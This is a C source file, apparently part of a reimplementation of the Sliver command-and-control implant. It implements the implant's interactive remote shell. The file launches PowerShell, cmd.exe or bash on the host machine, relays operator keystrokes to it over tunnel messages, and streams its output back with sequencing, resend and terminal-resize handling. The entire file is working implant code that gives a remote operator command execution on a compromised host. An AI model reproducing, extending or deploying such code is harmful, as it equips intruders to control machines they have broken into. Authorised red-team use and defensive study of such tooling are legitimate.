/* src/modes/shell.c - interactive shell over Sliver tunnel messages.
 *
 * Protocol (mirrors the Go implant):
 *   ShellReq{Path,...}  -> Shell{Pid, TunnelID}   (response envelope)
 *   TunnelData{TunnelID, Data} -> bytes to the child's stdin (no response)
 *   TunnelData{TunnelID, Data} <- child stdout, sent by the reader thread
 *   TunnelData{TunnelID, Closed} -> peer closed, child stdin is closed
 *
 * Two carriers exist for the child: pipes (sliver_child_spawn) and a pseudo
 * terminal (sliver_pty_spawn). ShellReq.EnablePTY picks the PTY when the host can
 * provide one; every path that cannot falls back to pipes, because the piped
 * shell is the code path that already ships.
 */
#include "sliver/rpc.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#if defined(_WIN32)
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#endif

#include "sliver/fs.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/proc.h"
#include "sliver/pty.h"

/* Out-of-order inbound frames kept per tunnel, and the cap for one cached frame.
 * Bounded: a peer that floods ahead of the window must not grow this without
 * limit, and a shell line is small anyway. */
#define SLIVER_SHELL_IN_WINDOW 64
#define SLIVER_SHELL_IN_MAX_FRAME 8192u

#define SLIVER_MAX_TUNNELS 8
#define SLIVER_SHELL_READ_CHUNK 16384
/* A PTY read is non-blocking: -2 means "nothing yet", so the reader polls. 10 ms
 * keeps keystroke echo imperceptible while costing a sleeping thread, not a spin
 * (the pipe path blocks inside read instead). */
#define SLIVER_SHELL_PTY_POLL_MS 10u
/* Flush threshold for tunnel output. Above this a burst is cut into several frames on purpose, so a
 * single frame stays small next to the envelope limit; below it we accumulate. */
#define SLIVER_SHELL_FLUSH_BYTES 4096u

typedef struct {
  uint64_t id;
  int used;
  int use_pty;
  sliver_pty_t pty;
  sliver_child_t *child;
  uint64_t sequence;
  uint64_t read_sequence;
  sliver_mutex_t *seq_lock; /* guards sequence/read_sequence across reader + session */
  /* Frames that arrived ahead of read_sequence (see the inbound handler). */
  struct {
    uint64_t seq;
    unsigned char *data;
    size_t len;
    int closed;
  } pending_in[SLIVER_SHELL_IN_WINDOW];
  size_t pending_in_count;
  uint64_t last_resend_ms;
  volatile int stop;
  int thread_running;
  int closing;
} shell_tunnel_t;

typedef int (*sliver_shell_send_fn)(uint32_t type, const void *data, size_t len);

static shell_tunnel_t g_tunnels[SLIVER_MAX_TUNNELS];
static sliver_shell_send_fn g_send = NULL;
static sliver_mutex_t *g_shell_lock = NULL;

static void shell_lock(void) {
  if (g_shell_lock == NULL) {
    g_shell_lock = sliver_mutex_create();
  }
  if (g_shell_lock != NULL) {
    sliver_mutex_lock(g_shell_lock);
  }
}

static void shell_unlock(void) {
  if (g_shell_lock != NULL) {
    sliver_mutex_unlock(g_shell_lock);
  }
}

void sliver_shell_set_sender(sliver_shell_send_fn fn) { g_send = fn; }

static shell_tunnel_t *tunnel_find(uint64_t id) {
  for (size_t i = 0; i < SLIVER_MAX_TUNNELS; ++i) {
    if (g_tunnels[i].used && !g_tunnels[i].closing && g_tunnels[i].id == id) {
      return &g_tunnels[i];
    }
  }
  return NULL;
}

static shell_tunnel_t *tunnel_alloc(uint64_t id, sliver_child_t *child, int use_pty,
                                    const sliver_pty_t *pty) {
  shell_lock();
  for (size_t i = 0; i < SLIVER_MAX_TUNNELS; ++i) {
    if (!g_tunnels[i].used) {
      memset(&g_tunnels[i], 0, sizeof(g_tunnels[i]));
      g_tunnels[i].used = 1;
      g_tunnels[i].id = id;
      g_tunnels[i].child = child;
      g_tunnels[i].use_pty = use_pty;
      if (use_pty && pty != NULL) {
        g_tunnels[i].pty = *pty;
      }
      g_tunnels[i].sequence = 0;
      g_tunnels[i].seq_lock = sliver_mutex_create();
      shell_unlock();
      return &g_tunnels[i];
    }
  }
  shell_unlock();
  return NULL;
}

/* Frees the carrier of a tunnel that has no reader thread left. The PTY owns its
 * child process, so closing it is also the terminate. */
static void tunnel_carrier_free(shell_tunnel_t *t) {
  if (t->use_pty) {
    sliver_pty_close(&t->pty);
  } else if (t->child != NULL) {
    sliver_child_free(t->child);
  }
  t->child = NULL;
  t->use_pty = 0;
}

/* Drops a tunnel that never got a reader thread: carrier, lock and slot. */
static void tunnel_discard(shell_tunnel_t *t) {
  if (t == NULL) {
    return;
  }
  shell_lock();
  tunnel_carrier_free(t);
  if (t->seq_lock != NULL) {
    sliver_mutex_destroy(t->seq_lock);
    t->seq_lock = NULL;
  }
  memset(t, 0, sizeof(*t));
  shell_unlock();
}

/* Releases a tunnel. While its reader thread still runs, ownership of the child
 * process object passes to that thread: freeing it here would leave the thread
 * reading from a freed handle (-> heap corruption / frozen session). */
static void tunnel_release(shell_tunnel_t *t) {
  if (t == NULL || !t->used) {
    return;
  }
  t->stop = 1;
  if (t->child != NULL) {
    /* Unblocks the reader thread's ReadFile so it can finish on its own. */
    sliver_child_terminate(t->child);
    sliver_child_close_stdin(t->child);
  }
  shell_lock();
  if (t->thread_running) {
    t->closing = 1;
    shell_unlock();
    return;
  }
  tunnel_carrier_free(t);
  memset(t, 0, sizeof(*t));
  shell_unlock();
}

void sliver_shell_shutdown(void) {
  shell_lock();
  for (size_t i = 0; i < SLIVER_MAX_TUNNELS; ++i) {
    g_tunnels[i].stop = 1;
    if (g_tunnels[i].child != NULL) {
      sliver_child_terminate(g_tunnels[i].child);
      sliver_child_close_stdin(g_tunnels[i].child);
    }
    g_tunnels[i].closing = 1;
  }
  shell_unlock();
}

/* Data frame. The cumulative acknowledgement rides along in Ack (Go never sends
 * a standalone ACK frame: such a frame would consume a sequence number and make
 * the peer drop the next real frame as a duplicate). */
static int shell_inbound_logged = 0;

static int send_tunnel_data(shell_tunnel_t *t, const void *data, size_t len, int closed) {
  sliver_buf_t msg;
  uint64_t seq;
  uint64_t ack;
  int rc;

  (void)closed; /* closing goes through MsgTunnelClose, never a data frame */
  if (g_send == NULL) {
    return -1;
  }
  if (t->seq_lock != NULL) {
    sliver_mutex_lock(t->seq_lock);
  }
  seq = t->sequence;
  ack = t->read_sequence;
  if (t->seq_lock != NULL) {
    sliver_mutex_unlock(t->seq_lock);
  }
  sliver_buf_init(&msg);
  if (sliver_tunnel_data_encode(&msg, data, len, 0, seq, t->id, ack) != 0) {
    sliver_buf_free(&msg);
    return -1;
  }
  rc = g_send(SLIVER_MSG_TUNNEL_DATA, msg.data, msg.len);
  LOG_DEBUG("shell: send_tunnel_data id=%llu seq=%llu ack=%llu len=%u rc=%d",
            (unsigned long long)t->id, (unsigned long long)seq, (unsigned long long)ack,
            (unsigned)len, rc);
  sliver_buf_free(&msg);
  if (rc == 0) {
    if (t->seq_lock != NULL) {
      sliver_mutex_lock(t->seq_lock);
    }
    t->sequence++;
    if (t->seq_lock != NULL) {
      sliver_mutex_unlock(t->seq_lock);
    }
  }
  return rc;
}

/* Terminal: MsgTunnelClose{TunnelData{Closed, Sequence = exclusive prefix}}. */
static int send_tunnel_close(shell_tunnel_t *t) {
  sliver_buf_t msg;
  uint64_t seq;
  int rc;

  if (g_send == NULL) {
    return -1;
  }
  if (t->seq_lock != NULL) {
    sliver_mutex_lock(t->seq_lock);
  }
  seq = t->sequence;
  if (t->seq_lock != NULL) {
    sliver_mutex_unlock(t->seq_lock);
  }
  sliver_buf_init(&msg);
  if (sliver_tunnel_close_encode(&msg, seq, t->id) != 0) {
    sliver_buf_free(&msg);
    return -1;
  }
  rc = g_send(SLIVER_MSG_TUNNEL_CLOSE, msg.data, msg.len);
  sliver_buf_free(&msg);
  return rc;
}

/* Gap recovery: ask the peer to resend from read_sequence (control frame). */
static int send_tunnel_resend(shell_tunnel_t *t) {
  sliver_buf_t msg;
  uint64_t seq;
  uint64_t ack;
  int rc;

  if (g_send == NULL) {
    return -1;
  }
  if (t->seq_lock != NULL) {
    sliver_mutex_lock(t->seq_lock);
  }
  seq = t->sequence;
  ack = t->read_sequence;
  if (t->seq_lock != NULL) {
    sliver_mutex_unlock(t->seq_lock);
  }
  sliver_buf_init(&msg);
  if (sliver_tunnel_resend_encode(&msg, seq, t->id, ack) != 0) {
    sliver_buf_free(&msg);
    return -1;
  }
  rc = g_send(SLIVER_MSG_TUNNEL_DATA, msg.data, msg.len);
  sliver_buf_free(&msg);
  return rc;
}

typedef struct {
  shell_tunnel_t *tunnel;
} shell_reader_arg_t;

/* Number of trailing bytes that belong to a UTF-8 sequence cut by the read
 * boundary, so the conversion never sees a half character. */
static size_t utf8_incomplete_tail(const unsigned char *b, size_t n) {
  size_t i;
  for (i = 1; i <= 3 && i <= n; ++i) {
    unsigned char c = b[n - i];
    if ((c & 0xC0) != 0x80) {
      size_t need = (c < 0x80) ? 1u : (c < 0xE0) ? 2u : (c < 0xF0) ? 3u : 4u;
      return need > i ? i : 0;
    }
  }
  return 0;
}

/* Frees every cached out-of-order frame. Called from the reader exit path and from
 * tunnel_release, i.e. while the tunnel is being torn down. */
static void tunnel_cache_free(shell_tunnel_t *t) {
  size_t i;

  if (t == NULL) {
    return;
  }
  for (i = 0; i < t->pending_in_count; ++i) {
    free(t->pending_in[i].data);
    t->pending_in[i].data = NULL;
    t->pending_in[i].len = 0;
  }
  t->pending_in_count = 0;
}

/* Stores one frame that is ahead of the window. Returns 0 on success, -1 when the
 * window is full (the caller then asks the peer to resend instead of growing it). */
static int tunnel_cache_put(shell_tunnel_t *t, const sliver_tunnel_data_t *td) {
  unsigned char *copy;

  if (t->pending_in_count >= SLIVER_SHELL_IN_WINDOW) {
    return -1;
  }
  copy = NULL;
  if (td->data_len != 0) {
    if (td->data_len > SLIVER_SHELL_IN_MAX_FRAME) {
      return -1; /* a shell line this big is not worth caching */
    }
    copy = (unsigned char *)malloc(td->data_len);
    if (copy == NULL) {
      return -1;
    }
    memcpy(copy, td->data, td->data_len);
  }
  t->pending_in[t->pending_in_count].seq = td->sequence;
  t->pending_in[t->pending_in_count].data = copy;
  t->pending_in[t->pending_in_count].len = td->data_len;
  t->pending_in[t->pending_in_count].closed = td->closed != 0;
  t->pending_in_count++;
  return 0;
}

/* Removes and returns the cached frame with `seq` (caller frees .data). */
static int tunnel_cache_take(shell_tunnel_t *t, uint64_t seq, unsigned char **data,
                            size_t *len, int *closed) {
  size_t i;

  for (i = 0; i < t->pending_in_count; ++i) {
    if (t->pending_in[i].seq == seq) {
      *data = t->pending_in[i].data;
      *len = t->pending_in[i].len;
      *closed = t->pending_in[i].closed;
      if (i + 1 < t->pending_in_count) {
        memmove(&t->pending_in[i], &t->pending_in[i + 1],
                (t->pending_in_count - i - 1) * sizeof(t->pending_in[0]));
      }
      t->pending_in_count--;
      return 1;
    }
  }
  return 0;
}

/* Operator keystrokes to the child, whichever carrier the tunnel uses. A PTY has
 * no separate stdin: the master is both directions and the peer's close ends at
 * MsgTunnelClose. */
static void tunnel_write_input(shell_tunnel_t *t, const void *payload, size_t len) {
  if (t == NULL || len == 0) {
    return;
  }
  if (t->use_pty) {
    (void)sliver_pty_write(&t->pty, payload, len);
  } else if (t->child != NULL) {
    (void)sliver_child_write(t->child, payload, len);
  }
}

static void shell_reader_thread(void *arg) {
  shell_reader_arg_t *r = (shell_reader_arg_t *)arg;
  shell_tunnel_t *t = r->tunnel;
  sliver_child_t *child = t->child;
  int use_pty = t->use_pty;
  char buf[SLIVER_SHELL_READ_CHUNK + 4];
  size_t carry_len = 0;

  for (;;) {
    long n;
    size_t total, tail, conv;
    if (t->stop) {
      break;
    }
    if (use_pty) {
      n = sliver_pty_read(&t->pty, buf + carry_len, SLIVER_SHELL_READ_CHUNK - carry_len);
      if (n == -2) {
        /* Nothing left to read: this is the natural flush point. Sending now keeps a keystroke's
         * echo at the poll latency while a burst (ls, seq) still travels in ~4 KiB frames instead of
         * one stream per byte. */
        if (carry_len != 0) {
          if (send_tunnel_data(t, buf, carry_len, 0) != 0) {
            break;
          }
          carry_len = 0;
        }
        sliver_sleep_ms(SLIVER_SHELL_PTY_POLL_MS);
        continue;
      }
      if (n <= 0) {
        break; /* 0: EOF (child exited / PTY closed); -1: unusable handle */
      }
      if (carry_len + (size_t)n < SLIVER_SHELL_FLUSH_BYTES) {
        carry_len += (size_t)n;
        continue; /* keep filling: one frame beats one stream per small read */
      }
    } else {
      n = sliver_child_read(child, buf + carry_len, SLIVER_SHELL_READ_CHUNK);
      if (n <= 0) {
        break;
      }
    }
    total = carry_len + (size_t)n;
    tail = utf8_incomplete_tail((const unsigned char *)buf, total);
    conv = total - tail;
    if (conv != 0) {
#if defined(_WIN32)
      size_t converted = 0;
      char acp[SLIVER_SHELL_READ_CHUNK * 2 + 8];
      if (sliver_acp_from_utf8(buf, conv, acp, sizeof(acp), &converted) == 0) {
        if (send_tunnel_data(t, acp, converted, 0) != 0) {
          break;
        }
      } else
#endif
      if (send_tunnel_data(t, buf, conv, 0) != 0) {
        break;
      }
    }
    memmove(buf, buf + conv, tail);
    carry_len = tail;
  }
  if (carry_len != 0 && !t->stop) {
    (void)send_tunnel_data(t, buf, carry_len, 0); /* flush an odd trailing byte */
  }
  if (!t->stop) {
    (void)send_tunnel_close(t);
  }
  /* Kill the child when the reader ends: a shell left behind after `exit` kept a
   * powershell.exe alive in the process list. Closing the PTY also terminates the
   * child it owns (ConPTY/close(2) + SIGTERM on POSIX). */
  if (use_pty) {
    sliver_pty_close(&t->pty);
  } else if (child != NULL) {
    sliver_child_terminate(child);
  }
  /* The reader owns the child object while it runs: it is the only thread that
   * may free it (see tunnel_release). */
  shell_lock();
  if (use_pty) {
    memset(&t->pty, 0, sizeof(t->pty));
    t->use_pty = 0;
  } else if (child != NULL) {
    sliver_child_free(child);
  }
  t->child = NULL;
  t->thread_running = 0;
  tunnel_cache_free(t);
  if (t->seq_lock != NULL) {
    sliver_mutex_destroy(t->seq_lock);
    t->seq_lock = NULL;
  }
  memset(t, 0, sizeof(*t));
  shell_unlock();
  free(r);
}

static uint64_t next_tunnel_id(void) {
  static uint64_t counter = 0;
  counter++;
  return ((uint64_t)sliver_now_ms() << 16) ^ (uint64_t)(sliver_current_pid() & 0xffff) ^ counter;
}

/* Picks the shell the way the Go implant does: PowerShell configured for UTF-8
 * when available, otherwise cmd.exe switched to code page 65001 so Chinese (and
 * any other non-ASCII) output does not arrive as OEM bytes. */
static size_t build_shell_argv(const char *requested, const char *argv[4], char *path_buf,
                               size_t cap) {
#if defined(_WIN32)
  char candidate[512];
  DWORD n = GetEnvironmentVariableA("SystemRoot", candidate, (DWORD)sizeof(candidate));
  static char ps_path[512];
  static char cmd_path[512];
  size_t argc = 0;

  if (requested != NULL && requested[0] != '\0') {
    (void)snprintf(path_buf, cap, "%s", requested);
    if (_stricmp(requested, "cmd.exe") == 0 || _stricmp(requested, "cmd") == 0) {
      argv[argc++] = "/K";
      argv[argc++] = "chcp 65001>nul";
    }
    return argc;
  }
  if (n > 0 && n < sizeof(candidate)) {
    (void)snprintf(ps_path, sizeof(ps_path),
                   "%s\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", candidate);
    (void)snprintf(cmd_path, sizeof(cmd_path), "%s\\System32\\cmd.exe", candidate);
    if (sliver_fs_exists(ps_path)) {
      (void)snprintf(path_buf, cap, "%s", ps_path);
      argv[argc++] = "-NoExit";
      argv[argc++] = "-Command";
      argv[argc++] = "[Console]::OutputEncoding=[Text.UTF8Encoding]::UTF8";
      return argc;
    }
    if (sliver_fs_exists(cmd_path)) {
      (void)snprintf(path_buf, cap, "%s", cmd_path);
      argv[argc++] = "/K";
      argv[argc++] = "chcp 65001>nul";
      return argc;
    }
  }
  (void)snprintf(path_buf, cap, "%s", "cmd.exe");
  argv[argc++] = "/K";
  argv[argc++] = "chcp 65001>nul";
  return argc;
#else
  (void)requested;
  (void)argv;
  /* bash first: /bin/sh is dash on Debian/Kali, which has no line editor and turns the arrow keys
   * into literal escape text. Fall back to /bin/sh when bash is not installed. */
  (void)snprintf(path_buf, cap, "%s",
                 sliver_fs_exists("/bin/bash") ? "/bin/bash" : "/bin/sh");
  return 0;
#endif
}

int sliver_rpc_handle_shell(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_shell_req_t sr;
  sliver_child_t *child = NULL;
  sliver_pty_t pty;
  int use_pty = 0;
  shell_tunnel_t *t;
  shell_reader_arg_t *arg;
  uint32_t pid = 0;
  uint64_t id;
  const char *argv[4];
  char shell_path[512];
  size_t argc;
  char err[256];

  memset(&pty, 0, sizeof(pty));
  if (sliver_shell_req_decode(req->data, req->data_len, &sr) != 0) {
    return -1;
  }
  /* Beacon has no duplex link to stream over, but its result queue can carry the
   * frames (buffered shell), so only refuse when neither capability is set. */
  if (!sliver_rpc_has_capability(SLIVER_CAP_TUNNEL) &&
      !sliver_rpc_has_capability(SLIVER_CAP_SHELL_BUFFERED)) {
    return sliver_shell_encode(out, sr.path, 0, 0, 0,
                               "shell is not available in beacon mode");
  }
  argc = build_shell_argv(sr.path, argv, shell_path, sizeof(shell_path));
  err[0] = '\0';
  /* EnablePTY asks for a terminal instead of pipes. A host without ConPTY, one
   * whose ConPTY does not carry the child's stdio, or a failing spawn must not
   * cost the operator the shell: fall back to the piped carrier and say which one
   * was used in the response's EnablePTY field. */
  if (sr.enable_pty) {
    uint16_t rows = (uint16_t)(sr.rows > 0xffffu ? 0xffffu : sr.rows);
    uint16_t cols = (uint16_t)(sr.cols > 0xffffu ? 0xffffu : sr.cols);
    if (!sliver_pty_available()) {
      LOG_INFO("shell: no usable PTY on this host, falling back to pipes");
    } else if (sliver_pty_spawn(shell_path, argv, argc, rows, cols, &pty) == 0) {
      use_pty = 1;
      pid = pty.pid;
      /* Report what the terminal actually got: the request carries 0x0 when the console cannot
       * measure its own window, and the platform layer then applies 80x24. Logging the request made
       * a working PTY look like it was 0 columns wide. */
      LOG_INFO("shell: PTY %ux%u for %s (pid=%u)%s", (unsigned)(cols != 0 ? cols : 80),
               (unsigned)(rows != 0 ? rows : 24), shell_path, pid,
               (cols != 0 && rows != 0) ? "" : " [console sent no size, 80x24 default]");
    } else {
      LOG_INFO("shell: no PTY for %s, falling back to pipes", shell_path);
    }
  }
  if (!use_pty) {
    if (sliver_child_spawn(shell_path, argv, argc, &child, &pid) != 0) {
      (void)snprintf(err, sizeof(err), "shell %.*s: cannot start (err %lu)",
                     (int)(sizeof(err) / 2), shell_path, sliver_child_last_error());
      return sliver_shell_encode(out, shell_path, 0, 0, 0, err);
    }
  }
  id = next_tunnel_id();
  /* The client allocates the tunnel id and sends it in ShellReq (field 8); we
   * must answer on that same tunnel or the client drops our frames. Only when
   * the request carries no id (older clients) do we pick one ourselves. */
  if (sr.tunnel_id != 0) {
    id = sr.tunnel_id;
  }
  t = tunnel_alloc(id, child, use_pty, &pty);
  /* INFO on purpose: an operator debugging "shell is silent" needs to see, without
   * --debug, whether the tunnel was opened and whether keystrokes reached stdin. */
  LOG_INFO("shell: tunnel %llu opened (path=%s pid=%u pty=%d)", (unsigned long long)id, shell_path,
           pid, use_pty);
  if (t == NULL) {
    if (use_pty) {
      sliver_pty_close(&pty);
    } else if (child != NULL) {
      sliver_child_terminate(child);
      sliver_child_free(child);
    }
    return sliver_shell_encode(out, sr.path, 0, pid, 0, "shell: tunnel table full");
  }
  arg = (shell_reader_arg_t *)calloc(1, sizeof(*arg));
  if (arg == NULL) {
    /* No reader means no one to drain or own the carrier: release it here instead
     * of leaving a PTY/child behind with an open tunnel slot. */
    LOG_WARN("shell: cannot allocate the reader argument");
    tunnel_discard(t);
    return sliver_shell_encode(out, sr.path, 0, pid, 0, "shell: no memory for the reader thread");
  }
  arg->tunnel = t;
  t->thread_running = 1;
  /* The reader thread owns `arg` and the child object until it exits. */
  sliver_thread_t *th = sliver_thread_create(shell_reader_thread, arg);
  if (th == NULL) {
    t->thread_running = 0;
    free(arg);
    LOG_WARN("shell: cannot start reader thread");
    tunnel_discard(t);
  } else {
    sliver_thread_detach(th);
  }
  LOG_DEBUG("shell: %s pid=%u tunnel=%llu", sr.path, pid, (unsigned long long)id);
  return sliver_shell_encode(out, sr.path, use_pty, pid, id, NULL);
}

int sliver_rpc_handle_tunnel_data(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_tunnel_data_t td;
  shell_tunnel_t *t;

  (void)out;
  if (sliver_tunnel_data_decode(req->data, req->data_len, &td) != 0) {
    return -2;
  }
  LOG_DEBUG("tunnel: inbound id=%llu len=%u seq=%llu ack=%llu closed=%d",
            (unsigned long long)td.tunnel_id, (unsigned)td.data_len,
            (unsigned long long)td.sequence, (unsigned long long)td.ack, td.closed);
  /* First keystrokes only: proves the console->implant direction works even when the
   * rest of the log is quiet, without spamming one line per byte. */
  if (shell_inbound_logged < 3) {
    shell_inbound_logged++;
    LOG_INFO("shell: %u byte(s) inbound on tunnel %llu (seq %llu)", (unsigned)td.data_len,
             (unsigned long long)td.tunnel_id, (unsigned long long)td.sequence);
  }
  if (sliver_portfwd_tunnel_data(&td)) {
    return -2;
  }
  if (sliver_rportfwd_tunnel_data(&td)) {
    return -2;
  }
  t = tunnel_find(td.tunnel_id);
  if (t == NULL) {
    /* Unknown tunnel: the Go implant simply drops such frames. Creating state
     * for them used to steal a portfwd slot and leave a sequence gap. */
    return -2;
  }
  {
    uint64_t want;
    int is_gap = 0;

    /* In-order frames are written immediately and drain the cache; frames ahead of
     * the window are cached so a single lost frame does not silence the tunnel. */
    unsigned char *ready[SLIVER_SHELL_IN_WINDOW];
    size_t ready_len[SLIVER_SHELL_IN_WINDOW];
    int ready_closed[SLIVER_SHELL_IN_WINDOW];
    size_t ready_count = 0;
    int resend = 0;
    size_t k;

    if (t->seq_lock != NULL) {
      sliver_mutex_lock(t->seq_lock);
    }
    want = t->read_sequence;
    if (td.sequence == want) {
      ready[ready_count] = NULL;
      ready_len[ready_count] = td.data_len;
      ready_closed[ready_count] = td.closed != 0;
      ready_count++;
      t->read_sequence++;
      /* Drain everything that was waiting for this frame. */
      for (;;) {
        unsigned char *data = NULL;
        size_t len = 0;
        int closed = 0;
        if (!tunnel_cache_take(t, t->read_sequence, &data, &len, &closed)) {
          break;
        }
        if (ready_count < SLIVER_SHELL_IN_WINDOW) {
          ready[ready_count] = data;
          ready_len[ready_count] = len;
          ready_closed[ready_count] = closed;
          ready_count++;
        } else {
          free(data);
        }
        t->read_sequence++;
      }
    } else if (td.sequence > want) {
      if (tunnel_cache_put(t, &td) != 0) {
        resend = 1; /* window full or frame too big: ask for a resend instead */
      }
      is_gap = 1;
    }
    /* A gap that is still open after a second means the peer's copy is gone too:
     * ask again, but never more than once per second. */
    if (t->pending_in_count != 0) {
      uint64_t now = (uint64_t)sliver_now_ms();
      if (now - t->last_resend_ms >= 1000) {
        t->last_resend_ms = now;
        resend = 1;
      }
    }
    if (t->seq_lock != NULL) {
      sliver_mutex_unlock(t->seq_lock);
    }

    for (k = 0; k < ready_count; ++k) {
      if (ready_len[k] != 0) {
        const void *payload = (k == 0 && ready[k] == NULL) ? td.data : ready[k];
        tunnel_write_input(t, payload, ready_len[k]);
      }
      if (ready_closed[k] && !t->use_pty) {
        /* A PTY has no separate stdin to close; the peer's MsgTunnelClose ends it. */
        sliver_child_close_stdin(t->child);
      }
      free(ready[k]); /* NULL for the frame that came in this call */
    }
    if (is_gap) {
      LOG_DEBUG("tunnel: gap on id=%llu (want %llu got %llu, cached %u)",
                (unsigned long long)t->id, (unsigned long long)want,
                (unsigned long long)td.sequence, (unsigned)t->pending_in_count);
    }
    if (resend) {
      (void)send_tunnel_resend(t);
    }
  }
  return -2;
}

int sliver_rpc_handle_tunnel_close(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_tunnel_data_t td;
  (void)out;
  if (sliver_tunnel_data_decode(req->data, req->data_len, &td) == 0) {
    if (!sliver_rportfwd_tunnel_close(td.tunnel_id) &&
        !sliver_portfwd_tunnel_close(td.tunnel_id)) {
      tunnel_release(tunnel_find(td.tunnel_id));
    }
  }
  return -2;
}

int sliver_rpc_handle_shell_resize(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_shell_resize_req_t rr;
  shell_tunnel_t *t;
  (void)out;
  /* The server awaits a response on the same envelope id (unary RPC): answer with
   * an empty message, otherwise the client times out. A piped shell has no size
   * to change, so the request is accepted and ignored there. */
  if (sliver_shell_resize_req_decode(req->data, req->data_len, &rr) != 0) {
    return 0;
  }
  t = tunnel_find(rr.tunnel_id);
  if (t == NULL) {
    LOG_DEBUG("shell: resize for unknown tunnel %llu", (unsigned long long)rr.tunnel_id);
    return 0;
  }
  if (!t->use_pty) {
    LOG_DEBUG("shell: resize ignored on pipe tunnel %llu", (unsigned long long)t->id);
    return 0;
  }
  {
    uint16_t rows = (uint16_t)(rr.rows > 0xffffu ? 0xffffu : rr.rows);
    uint16_t cols = (uint16_t)(rr.cols > 0xffffu ? 0xffffu : rr.cols);
    int rc = sliver_pty_resize(&t->pty, rows, cols);
    if (rc == 0) {
      LOG_INFO("shell: tunnel %llu resized to %ux%u", (unsigned long long)t->id, (unsigned)cols,
               (unsigned)rows);
    } else {
      LOG_WARN("shell: resize of tunnel %llu to %ux%u failed", (unsigned long long)t->id,
               (unsigned)cols, (unsigned)rows);
    }
  }
  return 0;
}










